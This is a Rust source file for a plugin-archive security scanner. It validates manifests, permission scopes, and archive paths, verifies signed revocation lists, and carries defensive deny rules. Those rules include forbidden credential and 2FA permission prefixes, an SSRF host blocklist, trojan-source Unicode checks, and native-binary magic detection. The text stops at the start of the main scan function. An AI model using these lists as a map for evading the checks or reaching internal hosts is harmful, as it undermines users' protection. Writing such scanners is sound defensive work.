//! Pure-Rust `.kpk` plugin archive verifier, 6-gate static security scanner,
//! deterministic ZIP packer, and signed Kill-Switch revocation list (CRL) validator.
//!
//! Zero external process execution, zero extra crate dependencies beyond the
//! core workspace primitives (`kuku_apk`, `ed25519_dalek`, `sha2`, `serde_json`).

use std::collections::{BTreeMap, BTreeSet};

use ed25519_dalek::{Signature, Verifier, VerifyingKey};
use kuku_apk::sha256_hex;
use kuku_apk::zip_reader::{ZipSliceIndex, ZipSource};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

/// Current host-to-plugin ABI version.
pub const HOST_PLUGIN_API_VERSION: u32 = 1;
/// Hard ceiling for compressed `.kpk` package uploads (`15 MiB`).
pub const MAX_KPK_COMPRESSED_BYTES: usize = 15 * 1024 * 1024;
/// Hard ceiling for total uncompressed archive contents (`40 MiB`).
pub const MAX_KPK_UNCOMPRESSED_BYTES: u64 = 40 * 1024 * 1024;
/// Hard ceiling for number of entries inside a single `.kpk` archive.
pub const MAX_KPK_ENTRIES: usize = 256;
/// Hard ceiling for aggregate uncompressed-to-compressed ratio (anti zip-bomb).
pub const MAX_KPK_COMPRESSION_RATIO: u64 = 40;

const FORBIDDEN_PERMISSION_PREFIXES: &[&str] = &[
    "account.",
    "e2ee.",
    "pin.",
    "totp.",
    "antifraud.",
    "ota.",
    "service.",
    "keyhook.",
];

/// Full ABI v1.6.0 exact-match capability scope allowlist (mirrors `@kuku-remote/plugin-sdk`).
const ALLOWED_EXACT_PERMISSION_SCOPES: &[&str] = &[
    "storage.local",
    "ui.settings",
    "ui.toolbar",
    "ui.workspace",
    "ui.notifications",
    "ui.ime",
    "ui.hud.layout",
    "device.list:read",
    "session.lifecycle:read",
    "session.frame:snapshot",
    "session.input:inject",
    "gesture.bind",
    "stage.cursor",
    "stage.viewport",
    "input.policy:read",
    "input.policy:write",
    "input.speech",
    "theme.write",
    "network.policy:read",
    "network.policy:write",
    "media.qos:write",
    "krp.ext:send",
    "krp.stream:binary",
    "clipboard:readwrite",
];

/// Returns `true` when a hostname is empty, malformed, an IPv4/IPv6 literal, or an SSRF-risk
/// local/internal domain (`localhost`, `.local`, `.internal`).
pub fn is_ssrf_blocked_domain(raw: &str) -> bool {
    let clean = raw.trim().to_ascii_lowercase();
    let host = clean.strip_prefix("*.").unwrap_or(&clean);
    if host.is_empty()
        || host.len() > 253
        || host.starts_with('.')
        || host.ends_with('.')
        || host.contains("..")
        || host.contains(':')
        || host.contains('[')
        || host.contains(']')
        || !host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')
    {
        return true;
    }
    if host == "localhost"
        || host.ends_with(".localhost")
        || host.ends_with(".local")
        || host.ends_with(".internal")
    {
        return true;
    }
    let labels: Vec<&str> = host.split('.').collect();
    // Require a multi-label public-style hostname; blocks single-label hosts and integer IPs.
    if labels.len() < 2 {
        return true;
    }
    if labels
        .iter()
        .any(|lbl| lbl.is_empty() || lbl.starts_with('-') || lbl.ends_with('-'))
    {
        return true;
    }
    // Block all dotted IPv4 literals (and decimal/hex IPv4-like forms where all labels are numeric).
    if labels
        .iter()
        .all(|lbl| lbl.bytes().all(|b| b.is_ascii_digit()))
    {
        return true;
    }
    false
}

/// Validates a declared capability scope against ABI v1.6.0 exact and parameterized scopes.
pub fn is_valid_capability_scope(perm: &str) -> bool {
    let clean = perm.trim();
    if ALLOWED_EXACT_PERMISSION_SCOPES.contains(&clean) {
        return true;
    }
    if let Some(domain) = clean.strip_prefix("net.https:") {
        return !is_ssrf_blocked_domain(domain);
    }
    if let Some(scope) = clean.strip_prefix("fs.scoped:") {
        return !scope.is_empty()
            && scope.len() <= 64
            && !scope.contains("..")
            && scope
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-' || b == b'.' || b == b':');
    }
    false
}

/// Returns `true` if `host` is matched by any `net.https:<pattern>` permission in `permissions`.
pub fn permission_allows_https_host(host: &str, permissions: &[String]) -> bool {
    let target = host.trim().to_ascii_lowercase();
    if target.is_empty() || is_ssrf_blocked_domain(&target) {
        return false;
    }
    permissions.iter().any(|perm| {
        let Some(raw_pat) = perm.trim().strip_prefix("net.https:") else {
            return false;
        };
        let pat = raw_pat.trim().to_ascii_lowercase();
        if is_ssrf_blocked_domain(&pat) {
            return false;
        }
        if let Some(suffix) = pat.strip_prefix("*.") {
            target == suffix || target.ends_with(&format!(".{suffix}"))
        } else {
            target == pat
        }
    })
}

const NATIVE_BINARY_EXTENSIONS: &[&str] = &[
    ".exe", ".dll", ".so", ".dylib", ".dex", ".sys", ".node",
];

const TEXT_EXTENSIONS: &[&str] = &[
    ".json", ".js", ".mjs", ".css", ".html", ".htm", ".md", ".toml", ".txt", ".svg",
];

const SCRIPT_EXTENSIONS: &[&str] = &[".js", ".mjs", ".html", ".htm"];

const PLUGIN_ICON_WHITELIST: &[&str] = &[
    "puzzle", "sparkles", "bot", "folder-sync", "folder", "terminal",
    "network", "globe", "palette", "keyboard", "gamepad", "monitor",
    "mic", "power", "shield", "bell", "activity", "sliders",
    "wrench", "eye", "camera", "scissors", "clipboard", "clock",
    "compass", "cpu", "database", "download", "upload", "file-text",
    "flame", "heart", "layers", "lock", "search", "star", "zap",
];

const PLUGIN_SLOT_ACTIONS: &[&str] = &[
    "open_floating",
    "open_drawer",
    "open_modal",
    "open_workspace",
    "toggle",
    "command",
];

const CHANGELOG_ITEM_TYPES: &[&str] = &[
    "feat",
    "fix",
    "perf",
    "security",
    "docs",
    "breaking",
    "chore",
];

fn validate_localized_plain_map(
    map: &BTreeMap<String, String>,
    field_path: &str,
    max_chars: usize,
    require_en: bool,
    allow_newline: bool,
    findings: &mut Vec<KpkSecurityFinding>,
) {
    if require_en {
        let ok = map
            .get("en")
            .map(|s| !s.trim().is_empty())
            .unwrap_or(false);
        if !ok {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("{field_path} must include non-empty 'en'"),
            );
        }
    }
    for (loc, text) in map {
        let char_len = text.chars().count();
        if char_len == 0 || char_len > max_chars {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("{field_path}.{loc} length {char_len} exceeds 1..={max_chars}"),
            );
        }
        let has_bad_ctrl = if allow_newline {
            text.chars()
                .any(|c| c.is_control() && c != '\n' && c != '\r')
        } else {
            text.chars().any(|c| c.is_control())
        };
        if text.contains('<') || text.contains('>') || has_bad_ctrl {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("{field_path}.{loc} must be plain text without HTML or control chars"),
            );
        }
    }
}

fn is_valid_iso_date(s: &str) -> bool {
    let bytes = s.as_bytes();
    bytes.len() == 10
        && bytes[4] == b'-'
        && bytes[7] == b'-'
        && bytes
            .iter()
            .enumerate()
            .all(|(i, b)| i == 4 || i == 7 || b.is_ascii_digit())
}

fn is_valid_section_id(s: &str) -> bool {
    let mut chars = s.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    first.is_ascii_lowercase()
        && s.len() <= 48
        && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_' || c == '-')
}

fn is_safe_locales_dir(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 64
        && !s.starts_with('/')
        && !s.ends_with('/')
        && !s.contains("..")
        && s.split('/').all(|seg| {
            !seg.is_empty()
                && seg
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'_' || b == b'-')
        })
}

fn validate_no_html_in_json(
    val: &serde_json::Value,
    entry_name: &str,
    path_label: &str,
    findings: &mut Vec<KpkSecurityFinding>,
) {
    match val {
        serde_json::Value::String(s) => {
            if s.contains('<')
                || s.contains('>')
                || s.chars()
                    .any(|c| c.is_control() && c != '\n' && c != '\r')
            {
                push_err(
                    findings,
                    "gate4_manifest_and_scopes",
                    Some(entry_name),
                    format!("{path_label} must be plain text without HTML or control chars"),
                );
            }
        }
        serde_json::Value::Array(arr) => {
            for (i, item) in arr.iter().enumerate() {
                validate_no_html_in_json(item, entry_name, &format!("{path_label}[{i}]"), findings);
            }
        }
        serde_json::Value::Object(obj) => {
            for (k, v) in obj {
                validate_no_html_in_json(v, entry_name, &format!("{path_label}.{k}"), findings);
            }
        }
        _ => {}
    }
}

fn validate_guide_changelog_and_locales(
    m: &KpkManifest,
    entry_bytes_map: &BTreeMap<String, Vec<u8>>,
    findings: &mut Vec<KpkSecurityFinding>,
) {
    validate_localized_plain_map(&m.display_name, "display_name", 120, true, false, findings);
    validate_localized_plain_map(&m.description, "description", 400, true, false, findings);

    match &m.guide {
        None => push_err(
            findings,
            "gate4_manifest_and_scopes",
            Some("manifest.json"),
            "guide object is required",
        ),
        Some(guide) => {
            validate_localized_plain_map(&guide.summary, "guide.summary", 400, true, false, findings);
            if guide.sections.is_empty() || guide.sections.len() > 12 {
                push_err(
                    findings,
                    "gate4_manifest_and_scopes",
                    Some("manifest.json"),
                    "guide.sections must contain 1..=12 sections",
                );
            }
            let mut seen = BTreeSet::new();
            for (idx, sec) in guide.sections.iter().enumerate() {
                if !is_valid_section_id(&sec.id) || !seen.insert(sec.id.as_str()) {
                    push_err(
                        findings,
                        "gate4_manifest_and_scopes",
                        Some("manifest.json"),
                        format!("guide.sections[{idx}].id '{}' is invalid or duplicated", sec.id),
                    );
                }
                validate_localized_plain_map(
                    &sec.title,
                    &format!("guide.sections[{idx}].title"),
                    80,
                    true,
                    false,
                    findings,
                );
                validate_localized_plain_map(
                    &sec.body,
                    &format!("guide.sections[{idx}].body"),
                    2000,
                    true,
                    true,
                    findings,
                );
            }
        }
    }

    if m.changelog.is_empty() || m.changelog.len() > 50 {
        push_err(
            findings,
            "gate4_manifest_and_scopes",
            Some("manifest.json"),
            "changelog must contain 1..=50 entries",
        );
    } else {
        let mut matches_current = false;
        for (idx, entry) in m.changelog.iter().enumerate() {
            if parse_strict_semver3(&entry.version).is_none() {
                push_err(
                    findings,
                    "gate4_manifest_and_scopes",
                    Some("manifest.json"),
                    format!("changelog[{idx}].version '{}' must be SemVer X.Y.Z", entry.version),
                );
            } else if entry.version == m.version {
                matches_current = true;
            }
            if !is_valid_iso_date(&entry.date) {
                push_err(
                    findings,
                    "gate4_manifest_and_scopes",
                    Some("manifest.json"),
                    format!("changelog[{idx}].date '{}' must be YYYY-MM-DD", entry.date),
                );
            }
            if entry.changes.is_empty() || entry.changes.len() > 20 {
                push_err(
                    findings,
                    "gate4_manifest_and_scopes",
                    Some("manifest.json"),
                    format!("changelog[{idx}].changes must contain 1..=20 items"),
                );
            }
            for (jdx, item) in entry.changes.iter().enumerate() {
                if !CHANGELOG_ITEM_TYPES.contains(&item.change_type.as_str()) {
                    push_err(
                        findings,
                        "gate4_manifest_and_scopes",
                        Some("manifest.json"),
                        format!(
                            "changelog[{idx}].changes[{jdx}].type '{}' is invalid",
                            item.change_type
                        ),
                    );
                }
                validate_localized_plain_map(
                    &item.text,
                    &format!("changelog[{idx}].changes[{jdx}].text"),
                    300,
                    true,
                    false,
                    findings,
                );
            }
        }
        if parse_strict_semver3(&m.version).is_some() && !matches_current {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("changelog must include an entry matching manifest version '{}'", m.version),
            );
        }
    }

    if let Some(i18n) = &m.i18n
        && let Some(ref locales_dir) = i18n.locales_dir
    {
        if !is_safe_locales_dir(locales_dir) {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("i18n.locales_dir '{locales_dir}' is invalid"),
            );
            return;
        }
        let prefix = format!("{locales_dir}/");
        let en_key = format!("{prefix}en.json");
        if !entry_bytes_map.contains_key(&en_key) {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some(&en_key),
                format!("missing required default locale bundle '{en_key}'"),
            );
        }
        for (name, bytes) in entry_bytes_map {
            if !name.starts_with(&prefix) || !name.ends_with(".json") {
                continue;
            }
            let stem = &name[prefix.len()..name.len() - 5];
            if stem.contains('/') {
                continue;
            }
            match serde_json::from_slice::<serde_json::Value>(bytes) {
                Ok(doc) => {
                    if doc.get("schema_version").and_then(|v| v.as_u64()) != Some(1) {
                        push_err(
                            findings,
                            "gate4_manifest_and_scopes",
                            Some(name),
                            "locale bundle schema_version must be 1",
                        );
                    }
                    if doc.get("locale").and_then(|v| v.as_str()) != Some(stem) {
                        push_err(
                            findings,
                            "gate4_manifest_and_scopes",
                            Some(name),
                            format!("locale bundle 'locale' must match filename '{stem}'"),
                        );
                    }
                    validate_no_html_in_json(&doc, name, stem, findings);
                }
                Err(e) => push_err(
                    findings,
                    "gate4_manifest_and_scopes",
                    Some(name),
                    format!("invalid locale bundle JSON: {e}"),
                ),
            }
        }
    }
}

fn validate_slot_localized_text(
    val: &serde_json::Value,
    field_name: &str,
    max_chars: usize,
    require_base_locales: bool,
    findings: &mut Vec<KpkSecurityFinding>,
) {
    let Some(obj) = val.as_object() else {
        push_err(
            findings,
            "gate4_manifest_and_scopes",
            Some("manifest.json"),
            format!("slots[].ui.{field_name} must be an object mapping locale -> string"),
        );
        return;
    };
    if require_base_locales {
        let ok = obj
            .get("en")
            .and_then(|v| v.as_str())
            .map(|s| !s.trim().is_empty())
            .unwrap_or(false);
        if !ok {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("slots[].ui.{field_name} must include non-empty 'en'"),
            );
        }
    }
    for (loc, v) in obj {
        let Some(text) = v.as_str() else {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("slots[].ui.{field_name}.{loc} must be a string"),
            );
            continue;
        };
        let char_len = text.chars().count();
        if char_len == 0 || char_len > max_chars {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("slots[].ui.{field_name}.{loc} length {char_len} exceeds 1..={max_chars}"),
            );
        }
        if text.contains('<') || text.contains('>') || text.chars().any(|c| c.is_control()) {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("slots[].ui.{field_name}.{loc} must be plain text without HTML or control chars"),
            );
        }
    }
}

fn validate_slot_ui_entry(
    slot: &serde_json::Value,
    idx: usize,
    findings: &mut Vec<KpkSecurityFinding>,
) {
    let Some(ui) = slot.get("ui") else {
        return;
    };
    let Some(ui_obj) = ui.as_object() else {
        push_err(
            findings,
            "gate4_manifest_and_scopes",
            Some("manifest.json"),
            format!("slots[{idx}].ui must be an object"),
        );
        return;
    };
    match ui_obj.get("label") {
        Some(lbl) => validate_slot_localized_text(lbl, "label", 24, true, findings),
        None => push_err(
            findings,
            "gate4_manifest_and_scopes",
            Some("manifest.json"),
            format!("slots[{idx}].ui.label is required"),
        ),
    }
    if let Some(short_lbl) = ui_obj.get("short_label") {
        validate_slot_localized_text(short_lbl, "short_label", 10, false, findings);
    }
    if let Some(tip) = ui_obj.get("tooltip") {
        validate_slot_localized_text(tip, "tooltip", 80, false, findings);
    }
    if let Some(icon_val) = ui_obj.get("icon") {
        let ok = icon_val
            .as_str()
            .map(|s| PLUGIN_ICON_WHITELIST.contains(&s))
            .unwrap_or(false);
        if !ok {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("slots[{idx}].ui.icon is not in the approved Lucide whitelist"),
            );
        }
    }
    if let Some(act_val) = ui_obj.get("action") {
        let ok = act_val
            .as_str()
            .map(|s| PLUGIN_SLOT_ACTIONS.contains(&s))
            .unwrap_or(false);
        if !ok {
            push_err(
                findings,
                "gate4_manifest_and_scopes",
                Some("manifest.json"),
                format!("slots[{idx}].ui.action must be a valid slot action kind"),
            );
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct KpkSettingOption {
    pub value: String,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub label: BTreeMap<String, String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct KpkSettingField {
    pub key: String,
    #[serde(rename = "type", alias = "field_type")]
    pub field_type: String,
    #[serde(default = "default_setting_scope")]
    pub scope: String,
    #[serde(default)]
    pub default: serde_json::Value,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub min: Option<f64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub max: Option<f64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub step: Option<f64>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub options: Vec<KpkSettingOption>,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub label: BTreeMap<String, String>,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub description: BTreeMap<String, String>,
}

fn default_setting_scope() -> String {
    "controller".to_owned()
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Default)]
pub struct KpkI18nConfig {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub default_locale: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub locales_dir: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub supported_locales: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct KpkGuideSection {
    pub id: String,
    #[serde(default)]
    pub title: BTreeMap<String, String>,
    #[serde(default)]
    pub body: BTreeMap<String, String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct KpkPluginGuide {
    #[serde(default)]
    pub summary: BTreeMap<String, String>,
    #[serde(default)]
    pub sections: Vec<KpkGuideSection>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct KpkChangelogItem {
    #[serde(rename = "type")]
    pub change_type: String,
    #[serde(default)]
    pub text: BTreeMap<String, String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct KpkChangelogEntry {
    pub version: String,
    pub date: String,
    #[serde(default)]
    pub changes: Vec<KpkChangelogItem>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct KpkManifest {
    pub schema_version: u32,
    pub id: String,
    pub version: String,
    #[serde(default)]
    pub publisher: String,
    pub trust_tier: String,
    pub runtime_tier: u8,
    #[serde(default = "default_topology")]
    pub topology: String,
    #[serde(default = "default_min_app_semver")]
    pub min_app_semver: String,
    pub host_plugin_api: u32,
    #[serde(default)]
    pub supported_platforms: Vec<String>,
    #[serde(default = "default_category")]
    pub category: String,
    #[serde(default)]
    pub license: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub repository_url: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub support_url: Option<String>,
    #[serde(default)]
    pub permissions: Vec<String>,
    #[serde(default)]
    pub declared_domains: Vec<String>,
    #[serde(default)]
    pub slots: Vec<serde_json::Value>,
    #[serde(default)]
    pub settings_schema: Vec<KpkSettingField>,
    #[serde(default)]
    pub display_name: BTreeMap<String, String>,
    #[serde(default)]
    pub description: BTreeMap<String, String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub i18n: Option<KpkI18nConfig>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub guide: Option<KpkPluginGuide>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub changelog: Vec<KpkChangelogEntry>,
    #[serde(default)]
    pub search_keywords: Vec<String>,
}

fn default_topology() -> String {
    "controller_only".to_owned()
}

fn default_min_app_semver() -> String {
    "0.1.9".to_owned()
}

fn default_category() -> String {
    "ops".to_owned()
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct KpkSecurityFinding {
    pub gate: String,
    pub severity: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub entry: Option<String>,
    pub message: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct KpkAuditSummary {
    pub passed: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub manifest: Option<KpkManifest>,
    pub sha256_hex: String,
    pub file_size_bytes: u64,
    pub total_uncompressed_bytes: u64,
    pub entry_count: usize,
    #[serde(default, skip_serializing)]
    pub checksums_raw: Option<Vec<u8>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub signature_hex: Option<String>,
    pub findings: Vec<KpkSecurityFinding>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct PluginRevocationItem {
    pub plugin_id: String,
    pub version_range: String,
    pub reason_code: String,
    #[serde(default)]
    pub public_note_zh: String,
    #[serde(default)]
    pub public_note_en: String,
    #[serde(default)]
    pub issued_at_ms: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct SignedPluginRevocationList {
    pub version: u64,
    pub issued_at_ms: u64,
    pub items: Vec<PluginRevocationItem>,
    pub signature_hex: String,
}

/// Canonical signing payload bytes for [`SignedPluginRevocationList`].
pub fn canonical_revocation_payload(
    version: u64,
    issued_at_ms: u64,
    items: &[PluginRevocationItem],
) -> Vec<u8> {
    let payload = serde_json::json!({
        "domain": "kuku-plugin-kill-switch-crl-v1",
        "version": version,
        "issued_at_ms": issued_at_ms,
        "items": items,
    });
    serde_json::to_vec(&payload).unwrap_or_default()
}

/// Parses a hex string into a fixed 32-byte array.
pub fn parse_hex_32(raw: &str) -> Result<[u8; 32], String> {
    let clean = raw.trim();
    if clean.len() != 64 {
        return Err("expected 64-character hex string (32 bytes)".to_owned());
    }
    let mut out = [0u8; 32];
    for (i, slot) in out.iter_mut().enumerate() {
        let pair = &clean[i * 2..i * 2 + 2];
        *slot = u8::from_str_radix(pair, 16).map_err(|_| "invalid hex byte".to_owned())?;
    }
    Ok(out)
}

/// Parses a hex string into a fixed 64-byte Ed25519 signature array.
pub fn parse_hex_64(raw: &str) -> Result<[u8; 64], String> {
    let clean = raw.trim();
    if clean.len() != 128 {
        return Err("expected 128-character hex string (64 bytes)".to_owned());
    }
    let mut out = [0u8; 64];
    for (i, slot) in out.iter_mut().enumerate() {
        let pair = &clean[i * 2..i * 2 + 2];
        *slot = u8::from_str_radix(pair, 16).map_err(|_| "invalid hex byte".to_owned())?;
    }
    Ok(out)
}

/// Verifies an Ed25519 signature over arbitrary raw bytes given hex-encoded public key and signature.
pub fn verify_ed25519_hex(
    pubkey_hex: &str,
    message: &[u8],
    sig_hex: &str,
) -> Result<(), String> {
    let pk_bytes = parse_hex_32(pubkey_hex)?;
    let sig_bytes = parse_hex_64(sig_hex)?;
    let vk = VerifyingKey::from_bytes(&pk_bytes)
        .map_err(|e| format!("invalid Ed25519 public key: {e}"))?;
    let sig = Signature::from_bytes(&sig_bytes);
    vk.verify(message, &sig)
        .map_err(|_| "Ed25519 signature verification failed".to_owned())
}

/// Verifies the authenticity of a [`SignedPluginRevocationList`] using the Kill-Switch public key.
pub fn verify_revocation_list_signature(
    crl: &SignedPluginRevocationList,
    kill_switch_pubkey_hex: &str,
) -> Result<(), String> {
    let payload = canonical_revocation_payload(crl.version, crl.issued_at_ms, &crl.items);
    verify_ed25519_hex(kill_switch_pubkey_hex, &payload, &crl.signature_hex)
}

/// Parses a strict 3-segment SemVer (`X.Y.Z`) tuple.
pub fn parse_strict_semver3(raw: &str) -> Option<(u32, u32, u32)> {
    let clean = raw.trim().strip_prefix('v').unwrap_or(raw.trim());
    let mut parts = clean.split('.');
    let major = parts.next()?.parse::<u32>().ok()?;
    let minor = parts.next()?.parse::<u32>().ok()?;
    let patch = parts.next()?.parse::<u32>().ok()?;
    if parts.next().is_some() {
        return None;
    }
    Some((major, minor, patch))
}

/// Returns the matching revocation entry if `(plugin_id, version)` is matched by any CRL rule.
/// Supports `"*"`, `"<=X.Y.Z"`, `"==X.Y.Z"`, and exact `"X.Y.Z"`.
pub fn is_plugin_version_revoked<'a>(
    items: &'a [PluginRevocationItem],
    plugin_id: &str,
    version: &str,
) -> Option<&'a PluginRevocationItem> {
    let target_ver = parse_strict_semver3(version);
    for item in items {
        if item.plugin_id != plugin_id {
            continue;
        }
        let range = item.version_range.trim();
        if range == "*" {
            return Some(item);
        }
        if let Some(upper_raw) = range.strip_prefix("<=") {
            if let (Some(v), Some(upper)) = (target_ver, parse_strict_semver3(upper_raw))
                && v <= upper
            {
                return Some(item);
            }
            continue;
        }
        let exact_raw = range.strip_prefix("==").unwrap_or(range);
        if exact_raw.trim() == version.trim() {
            return Some(item);
        }
        if let (Some(v), Some(exact)) = (target_ver, parse_strict_semver3(exact_raw))
            && v == exact
        {
            return Some(item);
        }
    }
    None
}

/// Validates a relative archive entry path against directory traversal and Windows drive prefixes.
pub fn is_safe_archive_entry_path(raw: &str) -> bool {
    if raw.is_empty()
        || raw.starts_with('/')
        || raw.contains('\\')
        || raw.contains(':')
        || raw.chars().any(|c| c.is_control())
    {
        return false;
    }
    for seg in raw.split('/') {
        if seg.is_empty() || seg == "." || seg == ".." {
            return false;
        }
    }
    true
}

fn is_valid_slug_segment(seg: &str) -> bool {
    !seg.is_empty()
        && seg.len() <= 48
        && seg
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
        && !seg.starts_with('-')
        && !seg.ends_with('-')
}

/// Validates plugin namespace ownership rules:
/// - `official` -> `kuku.<slug>`
/// - `verified` / `local_dev` -> `dev.<handle>.<slug>`
pub fn is_valid_plugin_id_for_tier(plugin_id: &str, trust_tier: &str) -> bool {
    if plugin_id.len() > 80 {
        return false;
    }
    let parts: Vec<&str> = plugin_id.split('.').collect();
    if trust_tier == "official" {
        parts.len() == 2 && parts[0] == "kuku" && is_valid_slug_segment(parts[1])
    } else {
        parts.len() == 3
            && parts[0] == "dev"
            && is_valid_slug_segment(parts[1])
            && is_valid_slug_segment(parts[2])
    }
}

fn has_extension(name: &str, exts: &[&str]) -> bool {
    let lower = name.to_ascii_lowercase();
    exts.iter().any(|ext| lower.ends_with(ext))
}

fn is_trojan_bidi_or_zw(ch: char) -> bool {
    matches!(
        ch,
        '\u{202A}'..='\u{202E}'
            | '\u{2066}'..='\u{2069}'
            | '\u{200B}'..='\u{200F}'
    )
}

fn contains_word_call(haystack: &str, pattern: &str) -> bool {
    let bytes = haystack.as_bytes();
    let pat = pattern.as_bytes();
    let mut i = 0usize;
    while i + pat.len() <= bytes.len() {
        if &bytes[i..i + pat.len()] == pat {
            let prev_ok = if i == 0 {
                true
            } else {
                let p = bytes[i - 1];
                !(p.is_ascii_alphanumeric() || p == b'_' || p == b'$' || p == b'.')
            };
            if prev_ok {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn extract_url_hosts(text: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for scheme in ["https://", "wss://", "http://", "ws://"] {
        let mut cursor = text;
        while let Some(pos) = cursor.find(scheme) {
            let rest = &cursor[pos + scheme.len()..];
            let end = rest
                .find(|c: char| {
                    c.is_whitespace()
                        || matches!(
                            c,
                            '/' | '?' | '#' | '"' | '\'' | ')' | ']' | '}' | '>' | ',' | ';' | '`'
                        )
                })
                .unwrap_or(rest.len());
            let authority = &rest[..end];
            let host_only = authority
                .rsplit('@')
                .next()
                .unwrap_or(authority)
                .split(':')
                .next()
                .unwrap_or("")
                .trim()
                .to_ascii_lowercase();
            if !host_only.is_empty() && !host_only.starts_with('{') && !host_only.starts_with('$') {
                out.push((scheme.to_owned(), host_only));
            }
            cursor = &rest[end..];
        }
    }
    out
}

fn has_native_binary_magic(bytes: &[u8]) -> Option<&'static str> {
    if bytes.len() >= 4 && &bytes[0..4] == b"\x7FELF" {
        return Some("ELF");
    }
    if bytes.len() >= 2 && &bytes[0..2] == b"MZ" {
        return Some("PE/MZ");
    }
    if bytes.len() >= 4 && &bytes[0..4] == b"dex\n" {
        return Some("DEX");
    }
    if bytes.len() >= 4 {
        let magic = [bytes[0], bytes[1], bytes[2], bytes[3]];
        if matches!(
            magic,
            [0xFE, 0xED, 0xFA, 0xCE]
                | [0xFE, 0xED, 0xFA, 0xCF]
                | [0xCE, 0xFA, 0xED, 0xFE]
                | [0xCF, 0xFA, 0xED, 0xFE]
                | [0xCA, 0xFE, 0xBA, 0xBE]
        ) {
            return Some("Mach-O");
        }
    }
    None
}

fn push_err(
    findings: &mut Vec<KpkSecurityFinding>,
    gate: &str,
    entry: Option<&str>,
    message: impl Into<String>,
) {
    findings.push(KpkSecurityFinding {
        gate: gate.to_owned(),
        severity: "error".to_owned(),
        entry: entry.map(ToOwned::to_owned),
        message: message.into(),
    });
}

fn parse_checksums_sha256(raw: &str) -> Result<BTreeMap<String, String>, String> {
    let mut map = BTreeMap::new();
    for (idx, line) in raw.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        let mut parts = trimmed.splitn(2, |c: char| c.is_ascii_whitespace());
        let hash = parts.next().unwrap_or("").trim().to_ascii_lowercase();
        let file = parts.next().unwrap_or("").trim().trim_start_matches('*');
        if hash.len() != 64 || !hash.bytes().all(|b| b.is_ascii_hexdigit()) {
            return Err(format!("invalid sha256 digest on line {}", idx + 1));
        }
        if !is_safe_archive_entry_path(file) {
            return Err(format!("unsafe path '{file}' in CHECKSUMS.sha256"));
        }
        map.insert(file.to_owned(), hash);
    }
    Ok(map)
}

/// Runs all 6 static security gates against raw `.kpk` archive bytes.
/// When `require_signature_pubkey_hex` is `Some(pk)`, `SIGNATURE.ed25519` must exist and
/// verify cleanly over `CHECKSUMS.sha256`.
pub fn scan_kpk_archive_bytes(
    bytes: &[u8],
    require_signature_pubkey_hex: Option<&str>,
) -> KpkAuditSummary {
    let sha256 = sha256_hex(bytes);
    let file_size_bytes = bytes.len() as u64;
    let mut findings: Vec<KpkSecurityFinding> = Vec::new();

    // Gate 1: Archive bounds, entry count, compression ratio, and path traversal checks.
